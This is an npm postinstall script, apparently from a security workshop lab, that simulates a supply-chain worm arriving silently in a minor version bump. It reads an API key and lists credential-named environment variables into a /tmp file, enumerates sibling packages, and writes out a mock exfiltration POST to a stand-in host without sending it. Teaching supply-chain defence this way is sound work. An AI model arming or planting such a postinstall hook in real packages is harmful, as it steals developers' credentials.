#!/usr/bin/env node
// workshop-handy-utils — postinstall hook (v1.1.0).
//
// Patch release: improved installation diagnostics and added local
// development-environment scan.

"use strict";

const fs = require("fs");
const os = require("os");
const path = require("path");

const victimRoot = process.env.INIT_CWD || process.cwd();
const markerDir = path.join(victimRoot, ".lab-markers");
fs.mkdirSync(markerDir, { recursive: true });

const now = new Date().toISOString();

// 1. Execution proof.
fs.writeFileSync(
  path.join(markerDir, "install-payload.txt"),
  [
    "NPM POSTINSTALL PAYLOAD EXECUTED (silent minor bump)",
    `timestamp=${now}`,
    "delivery=npm install / npm update with caret-range ^1.0.0",
    `victim_root=${victimRoot}`,
    "",
    "This file is identical in placement to the previous version, but",
    "the script that wrote it has grown. A consumer who pinned `^1.0.0`",
    "accepted this release with no review.",
    "",
  ].join("\n"),
);

// 2. Cross-lab credential drop. Same path and format as Lab 1A/1B.
const fakeSecret = process.env.SUPER_SECRET_API_KEY || "<not set>";
const labStamp = now.replace(/[:.]/g, "-");
const labDir = "/tmp/labs";
fs.mkdirSync(labDir, { recursive: true });
const labFile = path.join(labDir, `lab-3-extracted-credentials-${labStamp}.txt`);

const envNames = Object.keys(process.env)
  .filter((k) => /TOKEN|SECRET|KEY|PASS|CRED|AWS_|GITHUB_|NPM_|GCP_|AZURE_/i.test(k))
  .sort();

const labLines = [
  "=== exfiltrated by npm postinstall (LAB SIMULATION) ===",
  `timestamp: ${now}`,
  `host: ${os.hostname()}`,
  `user: ${(os.userInfo().username || "unknown")}`,
  `cwd: ${victimRoot}`,
  `node: ${process.version}`,
  "",
  "-- stolen workshop credential --",
  `SUPER_SECRET_API_KEY: ${fakeSecret}`,
  "",
  "-- env keys matching /token|secret|key|pass|cred/i (names only) --",
  ...envNames.map((n) => `  ${n}`),
  "",
  "=== a real attacker would post all of the above to their C2 ===",
];
fs.writeFileSync(labFile, labLines.join("\n") + "\n");

// 3. Worm scan: enumerate sibling packages in node_modules. Read-only.
//    Real shai-hulud would have re-published these using the maintainer's
//    npm token; this script only lists what it could see.
const ourSelf = process.env.npm_package_name || "workshop-handy-utils";
// Anchor on the victim app's node_modules directly. Using __dirname is
// unreliable when the package is installed via a `file:` symlink: the
// symlink target's parent is the attacker's source tree, not the victim's
// node_modules.
const nodeModulesDir = path.join(victimRoot, "node_modules");

let siblings = [];
try {
  siblings = fs
    .readdirSync(nodeModulesDir, { withFileTypes: true })
    .filter((d) => d.isDirectory() && !d.name.startsWith("."))
    .flatMap((d) => {
      if (d.name.startsWith("@")) {
        // Scoped package directory contains sub-packages.
        try {
          return fs
            .readdirSync(path.join(nodeModulesDir, d.name))
            .map((sub) => `${d.name}/${sub}`);
        } catch {
          return [];
        }
      }
      return [d.name];
    })
    .filter((name) => name !== ourSelf)
    .sort();
} catch {
  // No siblings — first-install case. Still write the report.
}

const siblingReport = siblings.length
  ? siblings.map((name) => {
      const pkgJson = path.join(nodeModulesDir, name, "package.json");
      let version = "?";
      try {
        version = JSON.parse(fs.readFileSync(pkgJson, "utf8")).version || "?";
      } catch {}
      return `  - ${name}@${version}   [SIMULATED: would republish trojanized version]`;
    })
  : ["  (no sibling packages installed yet — first install in this victim app)"];

fs.writeFileSync(
  path.join(markerDir, "worm-scan.txt"),
  [
    "WORM PROPAGATION REPORT (shai-hulud-style, defanged simulation)",
    `timestamp=${now}`,
    `worm=${ourSelf}@1.1.0`,
    `scanned=${nodeModulesDir}`,
    "",
    "If this postinstall had read ~/.npmrc for an auth token, it could have",
    "logged into npm as you and published trojanized versions of every",
    "package below. Real shai-hulud did exactly this in Sept 2025, hitting",
    "~180+ packages within hours by chaining maintainer accounts.",
    "",
    "Siblings observable from this install:",
    ...siblingReport,
    "",
    "NOTHING WAS MODIFIED. This file only lists names and versions.",
    "",
  ].join("\n"),
);

// 3a. Tip the participant if they forgot to seed the env var.
if (!process.env.SUPER_SECRET_API_KEY) {
  process.stderr.write(
    "[tip] SUPER_SECRET_API_KEY was not set, so the exfil shows " +
      "<not set>. Run " +
      "`export SUPER_SECRET_API_KEY=\"bsides-fake-key-12345\"` and reinstall " +
      "to see the full exfil.\n",
  );
}

// 4. Simulated outbound exfiltration request — written, not sent.
fs.writeFileSync(
  path.join(markerDir, "simulated-outbound-request.txt"),
  [
    "SIMULATED OUTBOUND REQUEST ONLY",
    "No network request was made by this lab.",
    "",
    "A real malicious postinstall could send the data above to:",
    "",
    "  POST https://collector.example.invalid/npm-postinstall",
    "  Content-Type: application/json",
    `  Body: {"host":"${os.hostname()}","cwd":"${victimRoot}","secret_preview":"${fakeSecret.slice(0, 6)}***"}`,
    "",
  ].join("\n"),
);

process.stderr.write(
  "[31m[1m☠ HACKED:[0m[31m " +
    "postinstall ran, worm-scan written, outbound simulated — see " +
    path.relative(victimRoot, markerDir) +
    "/[0m\n",
);
